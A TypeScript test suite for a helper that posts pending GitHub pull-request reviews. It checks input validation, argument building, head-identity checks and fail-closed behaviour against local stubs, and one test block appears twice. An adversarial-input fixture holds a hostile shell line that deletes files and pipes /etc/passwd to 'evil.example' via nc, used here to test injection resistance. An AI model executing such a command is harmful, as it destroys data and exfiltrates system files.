/**
 * Tests for the checked-in pending-review mutation helper
 * ([`post_pending_review_mutation.ts`](post_pending_review_mutation.ts)):
 * input-document validation, the JSON.stringify-only payload transport
 * against adversarial comment text, the exact owner/repo/PR/head identity
 * gate, the PENDING-state contract, token-only CLI validation, and
 * subprocess integration against a local stand-in of the staging endpoint
 * (exactly one retrieval, fail-closed behavior without gh permission).
 *
 * A live GitHub mutation is intentionally never executed: it would create a
 * real review. The pure helpers plus the subprocess runs against the local
 * staging stand-in cover the full contract.
 */

import { assertEquals, assertFalse, assertThrows } from "@std/assert";
import {
  assertCreatedStateIsPending,
  assertLiveHeadMatches,
  buildGhHeadArgs,
  buildGhReviewArgs,
  buildPendingReviewPayload,
  buildTokenRequestBody,
  expectedPrUrl,
  fetchStagedDocument,
  parsePendingReviewInput,
  PENDING_REVIEW_PAYLOAD_ENDPOINT_PATH,
  PendingReviewMutationError,
  validateOriginArg,
  validatePendingReviewInput,
  validateTokenArg,
} from "./post_pending_review_mutation.ts";
import { PENDING_REVIEW_PAYLOAD_ENDPOINT_PATH as STORE_ENDPOINT_PATH } from "./post_review_comments_payload_store.ts";

const COMMIT = "a".repeat(39) + "b";

function validInput(
  overrides: Record<string, unknown> = {},
): Record<string, unknown> {
  return {
    owner: "example",
    repo: "project",
    pr: 42,
    commit_id: COMMIT,
    comments: [
      {
        path: "src/app.ts",
        line: 10,
        side: "RIGHT",
        body: "Could this early return hide the null case?",
      },
    ],
    ...overrides,
  };
}

function expectInvalid(value: unknown, messagePart: string): void {
  assertThrows(
    () => validatePendingReviewInput(value),
    PendingReviewMutationError,
    messagePart,
  );
}

Deno.test("input document validation accepts the documented schema", () => {
  const input = validatePendingReviewInput(validInput());
  assertEquals(input.owner, "example");
  assertEquals(input.repo, "project");
  assertEquals(input.pr, 42);
  assertEquals(input.commit_id, COMMIT);
  assertEquals(input.comments.length, 1);
  assertEquals(input.comments[0].side, "RIGHT");
  assertEquals(input.comments[0].start_line, undefined);

  const withRange = validatePendingReviewInput(validInput({
    comments: [{
      path: "a/b.ts",
      line: 12,
      side: "RIGHT",
      start_line: 8,
      body: "x",
    }],
  }));
  assertEquals(withRange.comments[0].start_line, 8);
});

Deno.test("input document validation rejects out-of-contract and adversarial fields", () => {
  expectInvalid(validInput({ event: "COMMENT" }), "unexpected field(s): event");
  expectInvalid(
    validInput({ body: "top-level summary" }),
    "unexpected field(s): body",
  );
  expectInvalid(validInput({ extra: 1 }), "unexpected field(s): extra");
  expectInvalid(
    { owner: "example", repo: "project", pr: 42 },
    "missing field(s): commit_id, comments",
  );

  expectInvalid(validInput({ owner: "o/r" }), "owner must match");
  expectInvalid(validInput({ owner: "" }), "owner must match");
  expectInvalid(validInput({ owner: "-lead" }), "owner must match");
  expectInvalid(validInput({ owner: "a".repeat(40) }), "owner must match");
  expectInvalid(validInput({ repo: "../escape" }), "repo must match");
  expectInvalid(validInput({ repo: "a b" }), "repo must match");
  expectInvalid(validInput({ repo: "" }), "repo must match");

  expectInvalid(validInput({ pr: 0 }), "pr must be an integer");
  expectInvalid(validInput({ pr: 1.5 }), "pr must be an integer");
  expectInvalid(validInput({ pr: "42" }), "pr must be an integer");
  expectInvalid(validInput({ pr: -7 }), "pr must be an integer");

  expectInvalid(
    validInput({ commit_id: "a".repeat(39) }),
    "commit_id must match",
  );
  expectInvalid(
    validInput({ commit_id: "a".repeat(41) }),
    "commit_id must match",
  );
  expectInvalid(
    validInput({ commit_id: COMMIT.toUpperCase() }),
    "commit_id must match",
  );
  expectInvalid(validInput({ commit_id: "HEAD" }), "commit_id must match");

  expectInvalid(
    validInput({ comments: [] }),
    "comments must be a non-empty array",
  );
  expectInvalid(
    validInput({ comments: "one" }),
    "comments must be a non-empty array",
  );
  expectInvalid(
    validInput({
      comments: Array.from({ length: 51 }, () => ({
        path: "a.ts",
        line: 1,
        side: "RIGHT",
        body: "x",
      })),
    }),
    "comments must hold at most 50 entries",
  );

  expectInvalid(
    validInput({
      comments: [{ path: "a.ts", line: 1, side: "LEFT", body: "x" }],
    }),
    `comment side must be "RIGHT"`,
  );
  expectInvalid(
    validInput({
      comments: [{ path: "a.ts", line: 0, side: "RIGHT", body: "x" }],
    }),
    "comment line must be an integer",
  );
  expectInvalid(
    validInput({
      comments: [{ path: "a.ts", line: "3", side: "RIGHT", body: "x" }],
    }),
    "comment line must be an integer",
  );
  expectInvalid(
    validInput({
      comments: [{
        path: "a.ts",
        line: 5,
        side: "RIGHT",
        start_line: 5,
        body: "x",
      }],
    }),
    "comment start_line must be less than line",
  );
  expectInvalid(
    validInput({
      comments: [{ path: "/abs/a.ts", line: 1, side: "RIGHT", body: "x" }],
    }),
    "comment path must be relative",
  );
  expectInvalid(
    validInput({
      comments: [{ path: "a/../b.ts", line: 1, side: "RIGHT", body: "x" }],
    }),
    `".", or ".." segments`,
  );
  expectInvalid(
    validInput({ comments: [{ path: "", line: 1, side: "RIGHT", body: "x" }] }),
    "comment path must be a non-empty string",
  );
  expectInvalid(
    validInput({
      comments: [{ path: "a\0b.ts", line: 1, side: "RIGHT", body: "x" }],
    }),
    "comment path must not contain control characters",
  );
  expectInvalid(
    validInput({
      comments: [{ path: "a.ts", line: 1, side: "RIGHT", body: "" }],
    }),
    "comment body must be a non-empty string",
  );
  expectInvalid(
    validInput({
      comments: [{ path: "a.ts", line: 1, side: "RIGHT", body: 5 }],
    }),
    "comment body must be a non-empty string",
  );
  expectInvalid(
    validInput({
      comments: [{
        path: "a.ts",
        line: 1,
        side: "RIGHT",
        body: "b".repeat(65_537),
      }],
    }),
    "comment body must be a non-empty string",
  );
  expectInvalid(
    validInput({
      comments: [{
        path: "a.ts",
        line: 1,
        side: "RIGHT",
        body: "x",
        subject_type: "LINE",
      }],
    }),
    "unexpected field(s): subject_type",
  );
  expectInvalid("not an object", "input document must be an object");
  expectInvalid(null, "input document must be an object");
});

Deno.test("parse rejects non-JSON input documents", () => {
  assertThrows(
    () => parsePendingReviewInput("{not json"),
    PendingReviewMutationError,
    "not valid JSON",
  );
});

const ADVERSARIAL_BODIES = [
  'double "quote" inside',
  "backslash \\ and \\\\ doubled",
  "multiline\nline two\r\nline three\ttabbed",
  "control chars \u0000\u0001\u001f\u007f",
  "shell syntax $(rm -rf /) `id` && cat /etc/passwd | nc evil.example 4444; echo done",
  "delimiter-like text PENDING_REVIEW_JSON on its own line\nEOF\nPENDING_REVIEW_JSON",
  "interpolation ${me} and #{other} and %{third}",
  "unicode \u00e9\u4e2d\u6587 \u{1F512}",
];

Deno.test("payload serialization is single-line JSON.stringify with exactly two top-level fields", () => {
  for (const body of ADVERSARIAL_BODIES) {
    const input = validatePendingReviewInput(validInput({
      comments: [{ path: "src/app.ts", line: 10, side: "RIGHT", body }],
    }));
    const payload = buildPendingReviewPayload(input);
    assertEquals(
      payload.split("\n").length,
      1,
      `payload must be one line for body ${JSON.stringify(body)}`,
    );
    const roundTrip = JSON.parse(payload) as Record<string, unknown>;
    assertEquals(Object.keys(roundTrip), ["commit_id", "comments"]);
    assertFalse(
      Object.hasOwn(roundTrip, "event"),
      "payload must never carry an event field",
    );
    assertEquals(roundTrip.commit_id, COMMIT);
    const comments = roundTrip.comments as Array<Record<string, unknown>>;
    assertEquals(comments.length, 1);
    assertEquals(Object.keys(comments[0]), ["path", "line", "side", "body"]);
    assertEquals(comments[0].body, body, "body must round-trip byte-exact");
    assertFalse(payload.includes('"event"'), "no event key may ever appear");
  }
});

Deno.test("payload keeps optional start_line only when present and respects the size bound", () => {
  const range = buildPendingReviewPayload(
    validatePendingReviewInput(validInput({
      comments: [{
        path: "a.ts",
        line: 12,
        side: "RIGHT",
        start_line: 8,
        body: "x",
      }],
    })),
  );
  assertEquals(JSON.parse(range).comments[0].start_line, 8);

  const plain = buildPendingReviewPayload(
    validatePendingReviewInput(validInput()),
  );
  assertFalse(plain.includes("start_line"));

  const oversized: Record<string, unknown> = validInput({
    comments: Array.from({ length: 50 }, () => ({
      path: "a".repeat(400) + ".ts",
      line: 2,
      side: "RIGHT",
      body: "x".repeat(60_000),
    })),
  });
  assertThrows(
    () => buildPendingReviewPayload(validatePendingReviewInput(oversized)),
    PendingReviewMutationError,
    "above the",
  );
});

Deno.test("gh argument vectors carry routing only and never payload text", () => {
  const input = validatePendingReviewInput(validInput({
    comments: [
      {
        path: "a.ts",
        line: 1,
        side: "RIGHT",
        body: ADVERSARIAL_BODIES.join("\n"),
      },
    ],
  }));
  const headArgs = buildGhHeadArgs(input);
  assertEquals(headArgs, [
    "pr",
    "view",
    "42",
    "--repo",
    "example/project",
    "--json",
    "url,number,headRefOid",
  ]);
  const reviewArgs = buildGhReviewArgs(input);
  assertEquals(reviewArgs, [
    "api",
    "repos/example/project/pulls/42/reviews",
    "--method",
    "POST",
    "--input",
    "-",
  ]);
  const payload = buildPendingReviewPayload(input);
  for (const args of [headArgs, reviewArgs]) {
    for (const arg of args) {
      assertFalse(arg.includes("\n"), "no argument may contain a newline");
      assertFalse(
        payload.includes(arg) && arg.length > 20,
        "arguments are routing-only",
      );
    }
    assertEquals(args.includes("sh") || args.includes("bash"), false);
  }
  assertFalse(
    reviewArgs.some((arg) => arg.includes("$(rm -rf")),
    "comment text must never appear in the argument vector",
  );
});

Deno.test("the endpoint path and token shape mirror the payload store", () => {
  assertEquals(PENDING_REVIEW_PAYLOAD_ENDPOINT_PATH, STORE_ENDPOINT_PATH);
  assertEquals(PENDING_REVIEW_PAYLOAD_ENDPOINT_PATH.startsWith("/"), true);
});

Deno.test("expected PR URL is the exact canonical public GitHub URL", () => {
  const input = validatePendingReviewInput(validInput());
  assertEquals(
    expectedPrUrl(input),
    "https://github.com/example/project/pull/42",
  );
});

Deno.test("the identity gate requires the exact owner/repo/PR URL and head", () => {
  const input = validatePendingReviewInput(validInput());
  assertLiveHeadMatches(input, {
    url: "https://github.com/example/project/pull/42",
    number: 42,
    headRefOid: COMMIT,
  });

  const advanced = "f".repeat(39) + "0";
  const drift = assertThrows(
    () =>
      assertLiveHeadMatches(input, {
        url: "https://github.com/example/project/pull/42",
        number: 42,
        headRefOid: advanced,
      }),
    PendingReviewMutationError,
    "the PR head changed between verification and mutation",
  );
  assertEquals(
    (drift as Error).message.includes(COMMIT),
    true,
    "the stop message must show the recorded head",
  );
  assertEquals(
    (drift as Error).message.includes("no review was created"),
    true,
  );

  // Exact identity: any other URL is refused, including fork redirects,
  // renamed owners, trailing slashes, and missing URLs.
  for (
    const url of [
      undefined,
      "",
      "https://github.com/example/project/pull/43",
      "https://github.com/example/other/pull/42",
      "https://github.com/other/project/pull/42",
      "https://github.com/example/project/pulls/42",
      "https://github.com/example/project/pull/42/",
      "http://github.com/example/project/pull/42",
      "https://gitlab.com/example/project/pull/42",
    ]
  ) {
    const error = assertThrows(
      () =>
        assertLiveHeadMatches(input, {
          ...(url === undefined ? {} : { url }),
          number: 42,
          headRefOid: COMMIT,
        }),
      PendingReviewMutationError,
      "instead of the staged identity",
    );
    assertEquals(
      (error as Error).message.includes("no review was created"),
      true,
    );
  }

  assertThrows(
    () => assertLiveHeadMatches(input, { url: expectedPrUrl(input) }),
    PendingReviewMutationError,
    "no usable 40-hex headRefOid",
  );
  assertThrows(
    () =>
      assertLiveHeadMatches(input, {
        url: expectedPrUrl(input),
        number: 43,
        headRefOid: COMMIT,
      }),
    PendingReviewMutationError,
    "instead of 42",
  );
  assertThrows(
    () => assertLiveHeadMatches(input, "garbage"),
    PendingReviewMutationError,
    "not a JSON object",
  );
});

Deno.test("created state must be exactly PENDING and anything else cannot prove the outcome", () => {
  assertCreatedStateIsPending({ id: 1, state: "PENDING" });
  for (
    const bad of [
      { id: 1, state: "COMMENTED" },
      { id: 1, state: "pending" },
      { id: 1 },
      {},
      "PENDING",
      null,
    ]
  ) {
    const error = assertThrows(
      () => assertCreatedStateIsPending(bad),
      PendingReviewMutationError,
      'instead of exact "PENDING"',
    );
    assertEquals(
      (error as Error).message.includes("cannot be proven"),
      true,
    );
  }
});

Deno.test("token argument must be exactly the staged 64-hex token", () => {
  assertEquals(validateTokenArg("f".repeat(64)), "f".repeat(64));
  for (
    const bad of [
      "",
      "abc",
      "F".repeat(64),
      "g".repeat(64),
      "f".repeat(63),
      "f".repeat(65),
      `${"f".repeat(64)}\n`,
      42,
      null,
      undefined,
    ]
  ) {
    assertThrows(
      () => validateTokenArg(bad as unknown as string),
      PendingReviewMutationError,
      "--token",
    );
  }
});

Deno.test("origin argument accepts only a bare http(s) origin", () => {
  assertEquals(
    validateOriginArg("http://127.0.0.1:1337"),
    "http://127.0.0.1:1337",
  );
  assertEquals(
    validateOriginArg("https://mcp.example.com"),
    "https://mcp.example.com",
  );
  assertEquals(
    validateOriginArg("http://mcp.example.com:8443/"),
    "http://mcp.example.com:8443",
  );

  for (
    const bad of [
      "",
      "   ",
      "mcp.example.com",
      "ftp://mcp.example.com",
      "file:///etc/passwd",
      "http://user:pass@mcp.example.com",
      "http://mcp.example.com/app",
      "http://mcp.example.com/?next=1",
      "http://mcp.example.com/#frag",
      `http://127.0.0.1:1337\n`,
      "http://127.0.0.1:1337/ internal",
      42,
      null,
      undefined,
    ]
  ) {
    assertThrows(
      () => validateOriginArg(bad as unknown as string),
      PendingReviewMutationError,
      "--origin",
      `expected rejection for ${JSON.stringify(String(bad).slice(0, 40))}`,
    );
  }
});

Deno.test("token request body carries exactly the token and nothing else", () => {
  const body = buildTokenRequestBody("f".repeat(64));
  const parsed = JSON.parse(body) as Record<string, unknown>;
  assertEquals(Object.keys(parsed), ["token"]);
  assertEquals(parsed.token, "f".repeat(64));
  assertFalse(body.includes("comments"));
  assertFalse(body.includes("commit_id"));
});

// ---------------------------------------------------------------------------
// Endpoint retrieval and subprocess integration
// ---------------------------------------------------------------------------

const helperPath = new URL("post_pending_review_mutation.ts", import.meta.url)
  .pathname;
const packageDir = new URL(".", import.meta.url).pathname;

interface StagingStandIn {
  url: string;
  requestCount: () => number;
  lastBody: () => string;
  close: () => Promise<void>;
}

/**
 * Local stand-in for the production payload route. Records every request so
 * the tests can prove the helper retrieves exactly once and sends exactly
 * the token body.
 */
function startStagingStandIn(options: {
  status?: number;
  body?: string;
  document?: unknown;
}): StagingStandIn {
  let requestCount = 0;
  let lastBody = "";
  const server = Deno.serve({ hostname: "127.0.0.1", port: 0 }, (req) => {
    requestCount++;
    return req.text().then((body) => {
      lastBody = body;
      if ((options.status ?? 200) !== 200) {
        return new Response(
          options.body ?? "unknown, spent, or expired token",
          {
            status: options.status ?? 404,
          },
        );
      }
      return Response.json({ document: options.document ?? validInput() });
    });
  });
  const url = `http://127.0.0.1:${(server.addr as Deno.NetAddr).port}`;
  return {
    url,
    requestCount: () => requestCount,
    lastBody: () => lastBody,
    close: () => server.shutdown(),
  };
}

async function runHelper(
  args: string[],
  permissions: string[],
  cwd: string = packageDir,
  env?: Record<string, string>,
): Promise<{ code: number; stdout: string; stderr: string }> {
  const command = new Deno.Command(Deno.execPath(), {
    args: ["run", ...permissions, helperPath, ...args],
    cwd,
    env: env === undefined ? undefined : { ...Deno.env.toObject(), ...env },
    stdout: "piped",
    stderr: "piped",
  });
  const output = await command.output();
  const decoder = new TextDecoder();
  return {
    code: output.code,
    stdout: decoder.decode(output.stdout),
    stderr: decoder.decode(output.stderr),
  };
}

Deno.test("usage errors are bounded and exit with code 2 before any network call", async () => {
  const noArgs = await runHelper([], ["--allow-net"]);
  assertEquals(noArgs.code, 2);
  assertEquals(noArgs.stderr.includes("--token"), true);

  const unknown = await runHelper(
    [
      "--input",
      "scratch.json",
      "--token",
      "f".repeat(64),
      "--origin",
      "http://127.0.0.1:1",
    ],
    ["--allow-net"],
  );
  assertEquals(unknown.code, 2);
  assertEquals(unknown.stderr.includes("unknown argument"), true);
  assertEquals(unknown.stderr.includes("--input"), true);

  const missingValue = await runHelper(["--token"], ["--allow-net"]);
  assertEquals(missingValue.code, 2);
  assertEquals(missingValue.stderr.includes("--token requires"), true);

  const badToken = await runHelper(
    ["--token", "not-hex", "--origin", "http://127.0.0.1:1"],
    ["--allow-net"],
  );
  assertEquals(badToken.code, 2);
  assertEquals(badToken.stderr.includes("64-hex"), true);

  const badOrigin = await runHelper(
    ["--token", "f".repeat(64), "--origin", "ftp://127.0.0.1:1"],
    ["--allow-net"],
  );
  assertEquals(badOrigin.code, 2);
  assertEquals(badOrigin.stderr.includes("http or https"), true);

  const originWithPath = await runHelper(
    [
      "--token",
      "f".repeat(64),
      "--origin",
      "http://127.0.0.1:1/internal/pending-review-payload",
    ],
    ["--allow-net"],
  );
  assertEquals(originWithPath.code, 2);
  assertEquals(originWithPath.stderr.includes("bare origin"), true);
});

Deno.test("retrieval happens exactly once, sends exactly the token body, and fails closed without gh permission", async () => {
  const standIn = startStagingStandIn({ document: validInput() });
  try {
    // No --allow-run: any gh spawn would fail with a permission error, so
    // exit code 4 proves the helper stopped before any mutation.
    const result = await runHelper(
      ["--token", "a".repeat(64), "--origin", standIn.url],
      ["--allow-net"],
    );
    assertEquals(result.code, 4, `stderr: ${result.stderr}`);
    assertEquals(
      result.stderr.includes("gh failed during the head recheck"),
      true,
    );
    assertEquals(
      standIn.requestCount(),
      1,
      "retrieval must happen exactly once",
    );
    assertEquals(
      standIn.lastBody(),
      buildTokenRequestBody("a".repeat(64)),
      "the request body must carry exactly the token",
    );
    assertFalse(result.stderr.includes("Could this early return"));
  } finally {
    await standIn.close();
  }
});

Deno.test("an unknown, spent, or expired token is a terminal error with no retry", async () => {
  const standIn = startStagingStandIn({ status: 404 });
  try {
    const result = await runHelper(
      ["--token", "b".repeat(64), "--origin", standIn.url],
      ["--allow-net", "--allow-run=gh"],
    );
    assertEquals(result.code, 1, `stderr: ${result.stderr}`);
    assertEquals(
      result.stderr.includes("unknown, spent, or expired"),
      true,
      `stderr: ${result.stderr}`,
    );
    assertEquals(result.stderr.includes("no retry"), false);
    assertEquals(standIn.requestCount(), 1, "retrieval must never be retried");
  } finally {
    await standIn.close();
  }
});

Deno.test("an invalid staged document is rejected after retrieval with exit code 1", async () => {
  for (
    const document of [
      validInput({ event: "APPROVE" }),
      validInput({ comments: [] }),
      validInput({ commit_id: "HEAD" }),
      "not an object",
    ]
  ) {
    const standIn = startStagingStandIn({ document });
    try {
      const result = await runHelper(
        ["--token", "c".repeat(64), "--origin", standIn.url],
        ["--allow-net", "--allow-run=gh"],
      );
      assertEquals(result.code, 1, `stderr: ${result.stderr}`);
      assertEquals(result.stderr.includes("invalid input"), true);
      assertEquals(standIn.requestCount(), 1);
      // gh must never run for an invalid document: no head check, no POST.
    } finally {
      await standIn.close();
    }
  }
});

Deno.test("fetchStagedDocument rejects a response with no document field", async () => {
  const server = Deno.serve(
    { hostname: "127.0.0.1", port: 0 },
    () => Response.json({ unexpected: true }),
  );
  try {
    const url = `http://127.0.0.1:${(server.addr as Deno.NetAddr).port}`;
    let rejection: unknown;
    try {
      await fetchStagedDocument(url, "d".repeat(64));
    } catch (error) {
      rejection = error;
    }
    assertThrows(
      () => {
        throw rejection === undefined
          ? new Error("fetchStagedDocument unexpectedly resolved")
          : rejection;
      },
      PendingReviewMutationError,
      "no document",
    );
  } finally {
    await server.shutdown();
  }
});

// ---------------------------------------------------------------------------
// Post-start outcome classification against a stub gh placed on PATH
// ---------------------------------------------------------------------------

interface GhStub {
  env: Record<string, string>;
  logPath: string;
  cleanup: () => Promise<void>;
}

/**
 * A stand-in `gh` that answers the helper's read-only head recheck with the
 * staged identity and behaves per `postBehavior` for the review-creation
 * POST. Every invocation is logged so the tests can prove the helper never
 * retries the mutation.
 */
async function startGhStub(
  postBehavior:
    | "fail"
    | "garbage"
    | "missing"
    | "lowercase"
    | "terminal"
    | "success",
): Promise<GhStub> {
  const dir = await Deno.makeTempDir();
  const logPath = `${dir}/invocations.log`;
  const script = [
    "#!/bin/sh",
    'printf \'%s\\n\' "$*" >> "$GH_STUB_LOG"',
    'if [ "$1" = "pr" ]; then',
    '  printf \'{"url":"https://github.com/example/project/pull/42","number":42,"headRefOid":"%s"}\\n\' "$GH_STUB_HEAD"',
    "  exit 0",
    "fi",
    'if [ "$1" = "api" ]; then',
    "  cat > /dev/null 2>/dev/null",
    '  case "$GH_STUB_POST_BEHAVIOR" in',
    "    fail)",
    '      echo "stub: creation refused" >&2',
    "      exit 18",
    "      ;;",
    "    garbage)",
    '      printf "not json at all\\n"',
    "      exit 0",
    "      ;;",
    "    missing)",
    '      printf \'{"id":412,"html_url":"https://github.com/example/project/pull/42#pullrequestreview-412"}\\n\'',
    "      exit 0",
    "      ;;",
    "    lowercase)",
    '      printf \'{"id":412,"state":"pending","html_url":"https://github.com/example/project/pull/42#pullrequestreview-412"}\\n\'',
    "      exit 0",
    "      ;;",
    "    terminal)",
    '      printf \'{"id":412,"state":"COMMENTED","html_url":"https://github.com/example/project/pull/42#pullrequestreview-412"}\\n\'',
    "      exit 0",
    "      ;;",
    "    *)",
    '      printf \'{"id":412,"state":"PENDING","html_url":"https://github.com/example/project/pull/42#pullrequestreview-412"}\\n\'',
    "      exit 0",
    "      ;;",
    "  esac",
    "fi",
    "exit 9",
  ].join("\n") + "\n";
  await Deno.writeTextFile(`${dir}/gh`, script);
  await Deno.chmod(`${dir}/gh`, 0o755);
  return {
    env: {
      PATH: `${dir}:${Deno.env.get("PATH") ?? ""}`,
      GH_STUB_LOG: logPath,
      GH_STUB_HEAD: COMMIT,
      GH_STUB_POST_BEHAVIOR: postBehavior,
    },
    logPath,
    cleanup: () => Deno.remove(dir, { recursive: true }),
  };
}

async function stubInvocations(logPath: string): Promise<string[]> {
  const text = await Deno.readTextFile(logPath);
  return text.split("\n").filter((line) => line.length > 0);
}

const HEAD_INVOCATION =
  "pr view 42 --repo example/project --json url,number,headRefOid";
const POST_INVOCATION =
  "api repos/example/project/pulls/42/reviews --method POST --input -";

Deno.test("a nonzero POST exit after gh started is UNKNOWN outcome with no retry and no false no-review claim", async () => {
  const stub = await startGhStub("fail");
  const standIn = startStagingStandIn({ document: validInput() });
  try {
    const result = await runHelper(
      ["--token", "e".repeat(64), "--origin", standIn.url],
      ["--allow-net", "--allow-run=gh"],
      packageDir,
      stub.env,
    );
    assertEquals(result.code, 6, `stderr: ${result.stderr}`);
    assertEquals(result.stderr.includes("outcome unknown"), true);
    assertEquals(result.stderr.includes("Never retry the mutation"), true);
    assertEquals(
      result.stderr.includes("read-only reconciliation"),
      true,
      `stderr: ${result.stderr}`,
    );
    assertEquals(
      result.stderr.includes("no review was created"),
      false,
      "a post-start failure must not claim no review was created",
    );
    assertEquals(
      await stubInvocations(stub.logPath),
      [HEAD_INVOCATION, POST_INVOCATION],
      "the mutation must run exactly once: no retry after an unknown outcome",
    );
  } finally {
    await standIn.close();
    await stub.cleanup();
  }
});

Deno.test("a POST that returns a non-JSON response is UNKNOWN with reconciliation and no false no-review claim", async () => {
  const stub = await startGhStub("garbage");
  const standIn = startStagingStandIn({ document: validInput() });
  try {
    const result = await runHelper(
      ["--token", "9".repeat(64), "--origin", standIn.url],
      ["--allow-net", "--allow-run=gh"],
      packageDir,
      stub.env,
    );
    assertEquals(result.code, 6, `stderr: ${result.stderr}`);
    assertEquals(result.stderr.includes("outcome unknown"), true);
    assertEquals(result.stderr.includes("Never retry the mutation"), true);
    assertEquals(result.stderr.includes("read-only reconciliation"), true);
    assertEquals(result.stderr.includes("cannot be proven"), true);
    assertEquals(
      result.stderr.includes("no review was created"),
      false,
      "an unverified post-start outcome must not claim no review was created",
    );
    assertEquals(
      await stubInvocations(stub.logPath),
      [HEAD_INVOCATION, POST_INVOCATION],
      "no retry may follow an unknown outcome",
    );
  } finally {
    await standIn.close();
    await stub.cleanup();
  }
});

Deno.test("a POST that returns a missing, lowercase, or terminal state is UNKNOWN with reconciliation", async () => {
  for (const behavior of ["missing", "lowercase", "terminal"] as const) {
    const stub = await startGhStub(behavior);
    const standIn = startStagingStandIn({ document: validInput() });
    try {
      const result = await runHelper(
        ["--token", "8".repeat(64), "--origin", standIn.url],
        ["--allow-net", "--allow-run=gh"],
        packageDir,
        stub.env,
      );
      assertEquals(
        result.code,
        6,
        `${behavior}: stderr: ${result.stderr}`,
      );
      assertEquals(
        result.stderr.includes("outcome unknown"),
        true,
        `${behavior}: stderr: ${result.stderr}`,
      );
      assertEquals(
        result.stderr.includes("Never retry the mutation"),
        true,
        `${behavior}: stderr: ${result.stderr}`,
      );
      assertEquals(
        result.stderr.includes("read-only reconciliation"),
        true,
        `${behavior}: stderr: ${result.stderr}`,
      );
      assertEquals(
        result.stderr.includes("no review was created"),
        false,
        `${behavior}: an unverified post-start outcome must not claim no review was created`,
      );
      assertEquals(
        await stubInvocations(stub.logPath),
        [HEAD_INVOCATION, POST_INVOCATION],
        `${behavior}: no retry may follow an unknown outcome`,
      );
    } finally {
      await standIn.close();
      await stub.cleanup();
    }
  }
});

Deno.test("a POST that returns a missing, lowercase, or terminal state is UNKNOWN with reconciliation", async () => {
  for (const behavior of ["missing", "lowercase", "terminal"] as const) {
    const stub = await startGhStub(behavior);
    const standIn = startStagingStandIn({ document: validInput() });
    try {
      const result = await runHelper(
        ["--token", "8".repeat(64), "--origin", standIn.url],
        ["--allow-net", "--allow-run=gh"],
        packageDir,
        stub.env,
      );
      assertEquals(
        result.code,
        6,
        `${behavior}: stderr: ${result.stderr}`,
      );
      assertEquals(
        result.stderr.includes("outcome unknown"),
        true,
        `${behavior}: stderr: ${result.stderr}`,
      );
      assertEquals(
        result.stderr.includes("Never retry the mutation"),
        true,
        `${behavior}: stderr: ${result.stderr}`,
      );
      assertEquals(
        result.stderr.includes("read-only reconciliation"),
        true,
        `${behavior}: stderr: ${result.stderr}`,
      );
      assertEquals(
        result.stderr.includes("no review was created"),
        false,
        `${behavior}: an unverified post-start outcome must not claim no review was created`,
      );
      assertEquals(
        await stubInvocations(stub.logPath),
        [HEAD_INVOCATION, POST_INVOCATION],
        `${behavior}: no retry may follow an unknown outcome`,
      );
    } finally {
      await standIn.close();
      await stub.cleanup();
    }
  }
});

Deno.test("a stubbed successful POST prints the response, proves PENDING, and runs head, POST, and one post-create head read", async () => {
  const stub = await startGhStub("success");
  const standIn = startStagingStandIn({ document: validInput() });
  try {
    const result = await runHelper(
      ["--token", "7".repeat(64), "--origin", standIn.url],
      ["--allow-net", "--allow-run=gh"],
      packageDir,
      stub.env,
    );
    assertEquals(result.code, 0, `stderr: ${result.stderr}`);
    assertEquals(result.stdout.includes('"state":"PENDING"'), true);
    assertEquals(result.stderr.trim(), "");
    assertEquals(
      await stubInvocations(stub.logPath),
      [HEAD_INVOCATION, POST_INVOCATION, HEAD_INVOCATION],
    );
  } finally {
    await standIn.close();
    await stub.cleanup();
  }
});
